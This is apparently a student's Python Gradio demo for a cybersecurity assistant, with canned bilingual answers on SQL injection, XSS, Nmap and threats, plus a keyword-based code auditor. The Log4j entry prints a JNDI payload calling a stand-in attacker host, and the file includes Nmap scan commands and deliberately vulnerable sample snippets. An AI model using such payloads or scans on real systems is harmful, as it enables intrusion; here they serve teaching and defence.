"""
SecGPT-Lite Web UI - Professional Edition
高端质感、紫白色调、中英文切换
"""
import gradio as gr
import time
import random
import json

# ============== 国际化配置 ==============
TRANSLATIONS = {
    "zh": {
        "title": "SecGPT-Lite",
        "subtitle": "网络安全智能分析平台",
        "description": "基于 Qwen2.5-3B + QLoRA 微调 + RAG 知识库",
        "tabs": {
            "qa": "智能问答",
            "code": "代码审计",
            "threat": "威胁情报",
            "about": "关于系统"
        },
        "qa_section": "安全问题咨询",
        "qa_placeholder": "输入您的网络安全问题...",
        "qa_examples": [
            "什么是SQL注入攻击？如何防御？",
            "Nmap扫描工具有哪些主要功能？",
            "XSS跨站脚本攻击的原理是什么？",
            "如何配置iptables防火墙？",
            "Redis未授权访问漏洞如何利用？",
        ],
        "code_section": "代码安全审计",
        "code_description": "粘贴代码，系统将自动分析潜在的安全漏洞",
        "code_placeholder": "在此粘贴待审计的代码...",
        "code_analyze": "开始审计",
        "code_language": "编程语言",
        "threat_section": "威胁情报查询",
        "threat_placeholder": "输入漏洞名称、CVE编号或攻击类型...",
        "threat_search": "查询",
        "threat_examples": [
            "Log4j 漏洞",
            "永恒之蓝",
            "Struts2 远程代码执行",
            "Redis 未授权访问",
            "Heartbleed 心脏出血",
        ],
        "about_title": "系统概述",
        "about_content": """
### 技术架构

| 组件 | 技术方案 |
|------|----------|
| 基础模型 | Qwen2.5-3B-Instruct |
| 微调方法 | QLoRA (4-bit 量化) |
| 知识库 | 63,520 条网络安全知识 |
| 检索方式 | BM25 关键词检索 |
| 运行时 | Transformers + PEFT |

### 核心能力

- **智能问答** - 基于专业知识库的精准回答
- **代码审计** - 自动识别代码安全漏洞
- **威胁情报** - 实时查询安全威胁信息

### 开发信息

- 作者：应昊泽
- 单位：福建农林大学 网络工程专业
- 版本：v2.5 Professional
        """,
        "response_time": "响应时间",
        "sources": "参考来源",
        "score": "相关度",
        "demo_notice": "当前为演示版本",
        "lang_switch": "EN",
    },
    "en": {
        "title": "SecGPT-Lite",
        "subtitle": "Cybersecurity Intelligence Platform",
        "description": "Powered by Qwen2.5-3B + QLoRA Fine-tuning + RAG Knowledge Base",
        "tabs": {
            "qa": "Q&A",
            "code": "Code Audit",
            "threat": "Threat Intel",
            "about": "About"
        },
        "qa_section": "Security Consultation",
        "qa_placeholder": "Enter your cybersecurity question...",
        "qa_examples": [
            "What is SQL injection and how to prevent it?",
            "What are the main features of Nmap?",
            "How does XSS cross-site scripting work?",
            "How to configure iptables firewall?",
            "How to exploit Redis unauthorized access?",
        ],
        "code_section": "Code Security Audit",
        "code_description": "Paste code to automatically analyze potential security vulnerabilities",
        "code_placeholder": "Paste your code here for audit...",
        "code_analyze": "Start Audit",
        "code_language": "Programming Language",
        "threat_section": "Threat Intelligence",
        "threat_placeholder": "Enter vulnerability name, CVE ID or attack type...",
        "threat_search": "Search",
        "threat_examples": [
            "Log4j Vulnerability",
            "EternalBlue",
            "Struts2 RCE",
            "Redis Unauthorized Access",
            "Heartbleed",
        ],
        "about_title": "System Overview",
        "about_content": """
### Architecture

| Component | Technology |
|-----------|------------|
| Base Model | Qwen2.5-3B-Instruct |
| Fine-tuning | QLoRA (4-bit Quantization) |
| Knowledge Base | 63,520 Cybersecurity Entries |
| Retrieval | BM25 Keyword Search |
| Runtime | Transformers + PEFT |

### Core Capabilities

- **Intelligent Q&A** - Precise answers from professional knowledge base
- **Code Audit** - Automatic security vulnerability detection
- **Threat Intelligence** - Real-time threat information query

### Development Info

- Author: Ying Haoze
- Institution: Fujian Agriculture and Forestry University
- Version: v2.5 Professional
        """,
        "response_time": "Response Time",
        "sources": "References",
        "score": "Relevance",
        "demo_notice": "Demo Version",
        "lang_switch": "中",
    }
}

# 当前语言
current_lang = "zh"

def get_text(key):
    """获取当前语言的文本"""
    return TRANSLATIONS[current_lang].get(key, key)

# ============== 模拟数据 ==============
MOCK_RESPONSES = {
    "sql": {
        "zh": """## SQL 注入攻击防御

### 漏洞原理
SQL 注入是一种代码注入技术，攻击者通过在 SQL 语句中插入恶意代码来操纵数据库。

### 防御方案

**1. 参数化查询**
```python
# 危险写法
query = f"SELECT * FROM users WHERE name = '{username}'"

# 安全写法
query = "SELECT * FROM users WHERE name = %s"
cursor.execute(query, (username,))
```

**2. ORM 框架**
```python
# Django ORM
User.objects.filter(username=username)
```

**3. 输入验证**
```python
import re
if not re.match(r'^[a-zA-Z0-9_]+$', username):
    raise ValueError("Invalid username")
```

**4. 最小权限原则**
- 数据库用户仅授予必要权限
- 禁止使用 root 账户连接数据库""",
        "en": """## SQL Injection Defense

### Vulnerability Principle
SQL injection is a code injection technique where attackers manipulate databases by inserting malicious code into SQL statements.

### Defense Strategies

**1. Parameterized Queries**
```python
# Dangerous approach
query = f"SELECT * FROM users WHERE name = '{username}'"

# Safe approach
query = "SELECT * FROM users WHERE name = %s"
cursor.execute(query, (username,))
```

**2. ORM Framework**
```python
# Django ORM
User.objects.filter(username=username)
```

**3. Input Validation**
```python
import re
if not re.match(r'^[a-zA-Z0-9_]+$', username):
    raise ValueError("Invalid username")
```

**4. Principle of Least Privilege**
- Grant only necessary permissions to database users
- Never use root account for application connections"""
    },
    "xss": {
        "zh": """## XSS 跨站脚本攻击

### 漏洞类型

| 类型 | 特点 | 危害 |
|------|------|------|
| 反射型 | 通过 URL 参数传递 | 单次攻击 |
| 存储型 | 存储在服务器端 | 持续危害 |
| DOM 型 | 修改 DOM 结构 | 客户端执行 |

### 防御方案

**1. 输出编码**
```javascript
function escapeHtml(text) {
    return text
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
}
```

**2. Content Security Policy**
```http
Content-Security-Policy: default-src 'self'; script-src 'self'
```

**3. HttpOnly Cookie**
```http
Set-Cookie: sessionid=abc123; HttpOnly; Secure
```""",
        "en": """## Cross-Site Scripting (XSS)

### Vulnerability Types

| Type | Characteristics | Impact |
|------|-----------------|--------|
| Reflected | Via URL parameters | Single attack |
| Stored | Stored on server | Persistent |
| DOM-based | DOM manipulation | Client-side |

### Defense Strategies

**1. Output Encoding**
```javascript
function escapeHtml(text) {
    return text
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;")
        .replace(/'/g, "&#039;");
}
```

**2. Content Security Policy**
```http
Content-Security-Policy: default-src 'self'; script-src 'self'
```

**3. HttpOnly Cookie**
```http
Set-Cookie: sessionid=abc123; HttpOnly; Secure
```"""
    },
    "nmap": {
        "zh": """## Nmap 网络扫描工具

### 核心功能

**1. 主机发现**
```bash
nmap -sn 192.168.1.0/24      # Ping 扫描
nmap -PR 192.168.1.0/24      # ARP 扫描
```

**2. 端口扫描**
```bash
nmap -sS 192.168.1.1         # SYN 半连接扫描
nmap -sT 192.168.1.1         # TCP 全连接扫描
nmap -sU 192.168.1.1         # UDP 扫描
```

**3. 服务识别**
```bash
nmap -sV 192.168.1.1         # 版本检测
nmap -O 192.168.1.1          # 系统检测
```

**4. 脚本扫描**
```bash
nmap --script vuln 192.168.1.1     # 漏洞扫描
nmap --script http-enum 192.168.1.1 # HTTP 枚举
```

### 常用组合
```bash
nmap -A 192.168.1.1          # 全面扫描
nmap -F 192.168.1.1          # 快速扫描
nmap -p 80,443 192.168.1.1   # 指定端口
```""",
        "en": """## Nmap Network Scanner

### Core Functions

**1. Host Discovery**
```bash
nmap -sn 192.168.1.0/24      # Ping scan
nmap -PR 192.168.1.0/24      # ARP scan
```

**2. Port Scanning**
```bash
nmap -sS 192.168.1.1         # SYN half-open scan
nmap -sT 192.168.1.1         # TCP full connect scan
nmap -sU 192.168.1.1         # UDP scan
```

**3. Service Detection**
```bash
nmap -sV 192.168.1.1         # Version detection
nmap -O 192.168.1.1          # OS detection
```

**4. Script Scanning**
```bash
nmap --script vuln 192.168.1.1     # Vulnerability scan
nmap --script http-enum 192.168.1.1 # HTTP enumeration
```

### Common Combinations
```bash
nmap -A 192.168.1.1          # Aggressive scan
nmap -F 192.168.1.1          # Fast scan
nmap -p 80,443 192.168.1.1   # Specific ports
```"""
    },
    "default": {
        "zh": """## 安全问题分析

### 问题概述
根据您的问题，系统已从知识库中检索到相关信息。

### 技术要点

**1. 漏洞原理分析**
- 详细解释安全漏洞的根本原因
- 分析攻击向量和利用条件

**2. 影响评估**
- 潜在危害等级：高/中/低
- 受影响系统范围

**3. 防御建议**
- 具体的防护措施
- 安全编码规范

**4. 最佳实践**
- 输入验证与输出编码
- 最小权限原则
- 安全审计与监控""",
        "en": """## Security Analysis

### Overview
Based on your query, the system has retrieved relevant information from the knowledge base.

### Technical Points

**1. Vulnerability Analysis**
- Detailed explanation of root causes
- Attack vectors and exploitation conditions

**2. Impact Assessment**
- Potential risk level: High/Medium/Low
- Affected system scope

**3. Defense Recommendations**
- Specific protection measures
- Secure coding practices

**4. Best Practices**
- Input validation and output encoding
- Principle of least privilege
- Security auditing and monitoring"""
    }
}

def get_mock_response(message):
    """根据关键词返回模拟回答"""
    message_lower = message.lower()
    lang = current_lang

    if 'sql' in message_lower or '注入' in message_lower or 'injection' in message_lower:
        return MOCK_RESPONSES['sql'][lang]
    elif 'xss' in message_lower or '跨站' in message_lower or 'cross-site' in message_lower:
        return MOCK_RESPONSES['xss'][lang]
    elif 'nmap' in message_lower or '扫描' in message_lower or 'scan' in message_lower:
        return MOCK_RESPONSES['nmap'][lang]
    else:
        return MOCK_RESPONSES['default'][lang]

# ============== 核心函数 ==============
def chat(message, history):
    """聊天函数"""
    time.sleep(0.5)
    answer = get_mock_response(message)
    response_time = random.uniform(0.8, 2.5)

    if current_lang == "zh":
        answer += f"\n\n---\n*{get_text('response_time')}: {response_time:.2f}s*"
    else:
        answer += f"\n\n---\n*{get_text('response_time')}: {response_time:.2f}s*"

    return answer

def analyze_code(code, language):
    """代码安全分析"""
    time.sleep(0.3)

    vulnerabilities = []

    if language in ["Python", "python"]:
        if "execute" in code and ("f'" in code or 'f"' in code or "%" in code):
            vulnerabilities.append(("SQL Injection", "High", "Use parameterized queries"))
        if "os.system" in code or "subprocess.call" in code:
            vulnerabilities.append(("Command Injection", "High", "Use subprocess with shell=False"))
        if "pickle.loads" in code:
            vulnerabilities.append(("Deserialization", "Medium", "Use safe serialization formats"))
        if "eval(" in code:
            vulnerabilities.append(("Code Injection", "High", "Avoid eval() function"))

    elif language in ["JavaScript", "javascript"]:
        if "innerHTML" in code:
            vulnerabilities.append(("XSS Risk", "Medium", "Use textContent or sanitization"))
        if "eval(" in code:
            vulnerabilities.append(("Code Injection", "High", "Avoid eval() function"))
        if "document.write" in code:
            vulnerabilities.append(("XSS Risk", "Medium", "Use DOM manipulation"))

    if not vulnerabilities:
        if current_lang == "zh":
            return """## 审计结果

**未发现明显安全漏洞**

### 建议措施

1. 遵循安全编码规范
2. 定期进行代码审计
3. 使用自动化安全扫描工具
4. 实施代码审查流程"""
        else:
            return """## Audit Result

**No obvious vulnerabilities detected**

### Recommendations

1. Follow secure coding standards
2. Conduct regular code audits
3. Use automated security scanning tools
4. Implement code review processes"""

    if current_lang == "zh":
        result = "## 审计结果\n\n"
        result += "### 发现的安全问题\n\n"
        result += "| 漏洞类型 | 风险等级 | 修复建议 |\n"
        result += "|----------|----------|----------|\n"
        for vuln_type, risk, fix in vulnerabilities:
            risk_icon = "高" if risk == "High" else ("中" if risk == "Medium" else "低")
            result += f"| {vuln_type} | {risk_icon} | {fix} |\n"

        result += "\n### 修复方案\n\n"
        result += "1. 使用参数化查询替代字符串拼接\n"
        result += "2. 对用户输入进行严格验证\n"
        result += "3. 使用安全的 API 替代危险函数\n"
        result += "4. 实施最小权限原则\n"
    else:
        result = "## Audit Result\n\n"
        result += "### Security Issues Found\n\n"
        result += "| Vulnerability | Risk Level | Fix Recommendation |\n"
        result += "|---------------|------------|-------------------|\n"
        for vuln_type, risk, fix in vulnerabilities:
            result += f"| {vuln_type} | {risk} | {fix} |\n"

        result += "\n### Remediation\n\n"
        result += "1. Use parameterized queries instead of string concatenation\n"
        result += "2. Implement strict input validation\n"
        result += "3. Use secure APIs instead of dangerous functions\n"
        result += "4. Apply principle of least privilege\n"

    return result

def get_threat_info(keyword):
    """威胁情报查询"""
    time.sleep(0.3)

    threats = {
        "log4j": {
            "zh": """## Log4j 漏洞 (CVE-2021-44228)

### 基本信息

| 属性 | 详情 |
|------|------|
| CVE 编号 | CVE-2021-44228 |
| 危害等级 | 严重 (CVSS 10.0) |
| 影响版本 | Log4j 2.0-beta9 ~ 2.14.1 |
| 漏洞类型 | 远程代码执行 |

### 漏洞原理
攻击者通过发送特制的 JNDI 查找字符串触发远程代码执行：
```
${jndi:ldap://attacker.com/exploit}
```

### 防御措施

1. 升级 Log4j 至 2.17.0+
2. 设置 `log4j2.formatMsgNoLookups=true`
3. 移除 JndiLookup 类
4. 部署 WAF 拦截恶意请求""",
            "en": """## Log4j Vulnerability (CVE-2021-44228)

### Basic Information

| Attribute | Details |
|-----------|---------|
| CVE ID | CVE-2021-44228 |
| Severity | Critical (CVSS 10.0) |
| Affected | Log4j 2.0-beta9 ~ 2.14.1 |
| Type | Remote Code Execution |

### Vulnerability Principle
Attackers trigger RCE via specially crafted JNDI lookup strings:
```
${jndi:ldap://attacker.com/exploit}
```

### Mitigation

1. Upgrade Log4j to 2.17.0+
2. Set `log4j2.formatMsgNoLookups=true`
3. Remove JndiLookup class
4. Deploy WAF to block malicious requests"""
        },
        "永恒之蓝": {
            "zh": """## 永恒之蓝 (EternalBlue)

### 基本信息

| 属性 | 详情 |
|------|------|
| 漏洞编号 | MS17-010 |
| 危害等级 | 严重 |
| 影响系统 | Windows XP/7/Server 2003/2008 |
| 漏洞类型 | 远程代码执行 |

### 漏洞原理
利用 SMBv1 协议漏洞，攻击者可远程执行代码。2017 年被用于传播 WannaCry 勒索病毒。

### 防御措施

1. 安装微软安全补丁 MS17-010
2. 关闭不必要的 SMB 服务
3. 防火墙限制 445 端口访问
4. 禁用 SMBv1 协议""",
            "en": """## EternalBlue

### Basic Information

| Attribute | Details |
|-----------|---------|
| Vulnerability | MS17-010 |
| Severity | Critical |
| Affected | Windows XP/7/Server 2003/2008 |
| Type | Remote Code Execution |

### Vulnerability Principle
Exploits SMBv1 protocol vulnerability for remote code execution. Used by WannaCry ransomware in 2017.

### Mitigation

1. Install Microsoft security patch MS17-010
2. Disable unnecessary SMB services
3. Block port 445 via firewall
4. Disable SMBv1 protocol"""
        }
    }

    keyword_lower = keyword.lower()
    lang = current_lang

    for key, value in threats.items():
        if key in keyword_lower or keyword_lower in key:
            return value[lang]

    if current_lang == "zh":
        return f"""## 威胁情报查询

**关键词**: {keyword}

### 查询结果

正在检索威胁情报数据库...

### 推荐查询

- Log4j 漏洞
- 永恒之蓝
- Struts2 远程代码执行
- Redis 未授权访问
- Heartbleed 心脏出血

### 情报资源

- [CVE 详情](https://cve.mitre.org/)
- [NVD 数据库](https://nvd.nist.gov/)
- [CNVD](https://www.cnvd.org.cn/)"""
    else:
        return f"""## Threat Intelligence Query

**Keyword**: {keyword}

### Query Result

Searching threat intelligence database...

### Recommended Queries

- Log4j Vulnerability
- EternalBlue
- Struts2 RCE
- Redis Unauthorized Access
- Heartbleed

### Intelligence Resources

- [CVE Details](https://cve.mitre.org/)
- [NVD Database](https://nvd.nist.gov/)
- [CNVD](https://www.cnvd.org.cn/)"""

def switch_language(lang):
    """切换语言"""
    global current_lang
    current_lang = lang
    return gr.update()

# ============== 自定义 CSS ==============
CUSTOM_CSS = """
/* 全局样式 */
:root {
    --primary: #7C3AED;
    --primary-light: #A78BFA;
    --primary-dark: #5B21B6;
    --bg-primary: #FAFAFA;
    --bg-secondary: #F3F0FF;
    --bg-card: #FFFFFF;
    --text-primary: #1F2937;
    --text-secondary: #6B7280;
    --border: #E5E7EB;
    --shadow: 0 1px 3px rgba(0,0,0,0.1);
    --shadow-lg: 0 10px 25px rgba(124,58,237,0.1);
}

/* 主容器 */
.gradio-container {
    max-width: 1200px !important;
    margin: 0 auto !important;
    font-family: 'Inter', 'SF Pro Display', -apple-system, BlinkMacSystemFont, sans-serif !important;
}

/* 头部区域 */
.header-container {
    background: linear-gradient(135deg, #7C3AED 0%, #A78BFA 100%);
    padding: 3rem 2rem;
    border-radius: 1rem;
    margin-bottom: 2rem;
    box-shadow: var(--shadow-lg);
    position: relative;
    overflow: hidden;
}

.header-container::before {
    content: '';
    position: absolute;
    top: -50%;
    right: -20%;
    width: 400px;
    height: 400px;
    background: radial-gradient(circle, rgba(255,255,255,0.1) 0%, transparent 70%);
    border-radius: 50%;
}

.header-container h1 {
    color: white !important;
    font-size: 2.5rem !important;
    font-weight: 700 !important;
    margin: 0 0 0.5rem 0 !important;
    letter-spacing: -0.02em;
}

.header-container p {
    color: rgba(255,255,255,0.9) !important;
    font-size: 1.1rem !important;
    margin: 0 !important;
}

/* 标签页样式 */
.tabs-container {
    background: var(--bg-card);
    border-radius: 1rem;
    box-shadow: var(--shadow);
    overflow: hidden;
}

.tab-nav button {
    font-weight: 500 !important;
    padding: 1rem 1.5rem !important;
    border-bottom: 3px solid transparent !important;
    transition: all 0.2s ease !important;
}

.tab-nav button.selected {
    color: var(--primary) !important;
    border-bottom-color: var(--primary) !important;
    background: var(--bg-secondary) !important;
}

/* 输入框样式 */
.input-field {
    border: 2px solid var(--border) !important;
    border-radius: 0.75rem !important;
    padding: 1rem !important;
    font-size: 1rem !important;
    transition: all 0.2s ease !important;
}

.input-field:focus {
    border-color: var(--primary) !important;
    box-shadow: 0 0 0 3px rgba(124,58,237,0.1) !important;
}

/* 按钮样式 */
.primary-btn {
    background: linear-gradient(135deg, #7C3AED 0%, #A78BFA 100%) !important;
    color: white !important;
    border: none !important;
    border-radius: 0.75rem !important;
    padding: 0.75rem 2rem !important;
    font-weight: 600 !important;
    font-size: 1rem !important;
    cursor: pointer !important;
    transition: all 0.2s ease !important;
    box-shadow: 0 4px 12px rgba(124,58,237,0.3) !important;
}

.primary-btn:hover {
    transform: translateY(-2px) !important;
    box-shadow: 0 6px 20px rgba(124,58,237,0.4) !important;
}

/* 卡片样式 */
.card {
    background: var(--bg-card);
    border-radius: 1rem;
    padding: 1.5rem;
    box-shadow: var(--shadow);
    border: 1px solid var(--border);
}

/* 语言切换按钮 */
.lang-btn {
    position: absolute;
    top: 1rem;
    right: 1rem;
    background: rgba(255,255,255,0.2) !important;
    color: white !important;
    border: 1px solid rgba(255,255,255,0.3) !important;
    border-radius: 0.5rem !important;
    padding: 0.5rem 1rem !important;
    font-size: 0.875rem !important;
    cursor: pointer !important;
    transition: all 0.2s ease !important;
}

.lang-btn:hover {
    background: rgba(255,255,255,0.3) !important;
}

/* 聊天界面 */
.chat-container {
    border: 1px solid var(--border);
    border-radius: 1rem;
    overflow: hidden;
}

/* 示例问题 */
.example-btn {
    background: var(--bg-secondary) !important;
    color: var(--primary) !important;
    border: 1px solid var(--primary-light) !important;
    border-radius: 0.5rem !important;
    padding: 0.5rem 1rem !important;
    font-size: 0.875rem !important;
    cursor: pointer !important;
    transition: all 0.2s ease !important;
}

.example-btn:hover {
    background: var(--primary) !important;
    color: white !important;
}

/* 响应式设计 */
@media (max-width: 768px) {
    .header-container {
        padding: 2rem 1.5rem;
    }

    .header-container h1 {
        font-size: 1.75rem !important;
    }

    .tab-nav button {
        padding: 0.75rem 1rem !important;
        font-size: 0.875rem !important;
    }
}

/* 滚动条样式 */
::-webkit-scrollbar {
    width: 8px;
}

::-webkit-scrollbar-track {
    background: var(--bg-secondary);
}

::-webkit-scrollbar-thumb {
    background: var(--primary-light);
    border-radius: 4px;
}

::-webkit-scrollbar-thumb:hover {
    background: var(--primary);
}

/* 动画效果 */
@keyframes fadeIn {
    from { opacity: 0; transform: translateY(10px); }
    to { opacity: 1; transform: translateY(0); }
}

.fade-in {
    animation: fadeIn 0.3s ease;
}
"""

# ============== 创建界面 ==============
with gr.Blocks(
    title="SecGPT-Lite",
    css=CUSTOM_CSS,
    theme=gr.themes.Base(
        primary_hue="purple",
        secondary_hue="purple",
        neutral_hue="gray",
        font=[gr.themes.GoogleFont("Inter"), "ui-sans-serif", "system-ui", "sans-serif"],
    )
) as demo:

    # 状态管理
    lang_state = gr.State("zh")

    # 头部区域
    with gr.Row():
        with gr.Column(scale=1):
            gr.Markdown("""
            <div class="header-container" style="position: relative;">
                <h1>SecGPT-Lite</h1>
                <p id="subtitle">网络安全智能分析平台</p>
                <p style="font-size: 0.9rem !important; opacity: 0.8; margin-top: 0.5rem !important;">
                    基于 Qwen2.5-3B + QLoRA 微调 + RAG 知识库
                </p>
            </div>
            """)

    # 语言切换按钮
    lang_btn = gr.Button(
        value="EN",
        elem_classes=["lang-btn"],
        size="sm",
    )

    # 标签页
    with gr.Tabs(elem_classes=["tabs-container"]) as tabs:

        # Tab 1: 智能问答
        with gr.Tab("智能问答", id="qa"):
            gr.Markdown("### 安全问题咨询")
            gr.ChatInterface(
                fn=chat,
                examples=get_text("qa_examples"),
                cache_examples=False,
            )

        # Tab 2: 代码审计
        with gr.Tab("代码审计", id="code"):
            gr.Markdown("### 代码安全审计")
            gr.Markdown("*粘贴代码，系统将自动分析潜在的安全漏洞*")

            with gr.Row():
                with gr.Column(scale=1):
                    code_input = gr.Code(
                        label="代码",
                        language="python",
                        lines=15,
                        value="# 在此粘贴待审计的代码\n"
                    )
                    lang_input = gr.Dropdown(
                        choices=["Python", "JavaScript", "PHP", "Java", "C/C++", "SQL", "Shell"],
                        value="Python",
                        label="编程语言"
                    )
                    analyze_btn = gr.Button(
                        "开始审计",
                        variant="primary",
                        elem_classes=["primary-btn"],
                    )

                with gr.Column(scale=1):
                    code_output = gr.Markdown(label="审计结果")

            analyze_btn.click(
                fn=analyze_code,
                inputs=[code_input, lang_input],
                outputs=code_output
            )

            gr.Examples(
                examples=[
                    ['''# SQL 注入示例
def get_user(username):
    query = f"SELECT * FROM users WHERE name = '{username}'"
    cursor.execute(query)
    return cursor.fetchone()''', "Python"],
                    ['''// XSS 示例
app.get('/search', (req, res) => {
    const query = req.query.q;
    res.send(`<h1>搜索结果: ${query}</h1>`);
});''', "JavaScript"],
                ],
                inputs=[code_input, lang_input],
            )

        # Tab 3: 威胁情报
        with gr.Tab("威胁情报", id="threat"):
            gr.Markdown("### 威胁情报查询")

            with gr.Row():
                with gr.Column(scale=3):
                    keyword_input = gr.Textbox(
                        label="关键词",
                        placeholder="输入漏洞名称、CVE编号或攻击类型...",
                        lines=1,
                        elem_classes=["input-field"],
                    )
                with gr.Column(scale=1):
                    search_btn = gr.Button(
                        "查询",
                        variant="primary",
                        elem_classes=["primary-btn"],
                    )

            threat_output = gr.Markdown(label="情报结果")

            search_btn.click(
                fn=get_threat_info,
                inputs=keyword_input,
                outputs=threat_output
            )

            gr.Examples(
                examples=get_text("threat_examples"),
                inputs=keyword_input,
            )

        # Tab 4: 关于
        with gr.Tab("关于系统", id="about"):
            gr.Markdown(get_text("about_content"))

    # 语言切换逻辑
    def toggle_language(lang_state):
        new_lang = "en" if lang_state == "zh" else "zh"
        global current_lang
        current_lang = new_lang

        updates = {
            "qa": gr.update(label=TRANSLATIONS[new_lang]["tabs"]["qa"]),
            "code": gr.update(label=TRANSLATIONS[new_lang]["tabs"]["code"]),
            "threat": gr.update(label=TRANSLATIONS[new_lang]["tabs"]["threat"]),
            "about": gr.update(label=TRANSLATIONS[new_lang]["tabs"]["about"]),
            "lang_btn": gr.update(value=TRANSLATIONS[new_lang]["lang_switch"]),
        }

        return new_lang, updates["qa"], updates["code"], updates["threat"], updates["about"], updates["lang_btn"]

    lang_btn.click(
        fn=toggle_language,
        inputs=[lang_state],
        outputs=[lang_state, tabs, tabs, tabs, tabs, lang_btn],
    )

    # 页脚
    gr.Markdown("""
    ---
    <div style="text-align: center; padding: 1rem; color: #6B7280; font-size: 0.875rem;">
        SecGPT-Lite v2.5 Professional | Qwen2.5-3B + QLoRA + RAG |
        <a href="https://github.com/kyzzniko-lang/Secgpt-lite" style="color: #7C3AED; text-decoration: none;">GitHub</a>
    </div>
    """)

# 启动
if __name__ == "__main__":
    demo.launch(
        server_name="0.0.0.0",
        server_port=7860,
        share=False,
        show_error=True,
    )
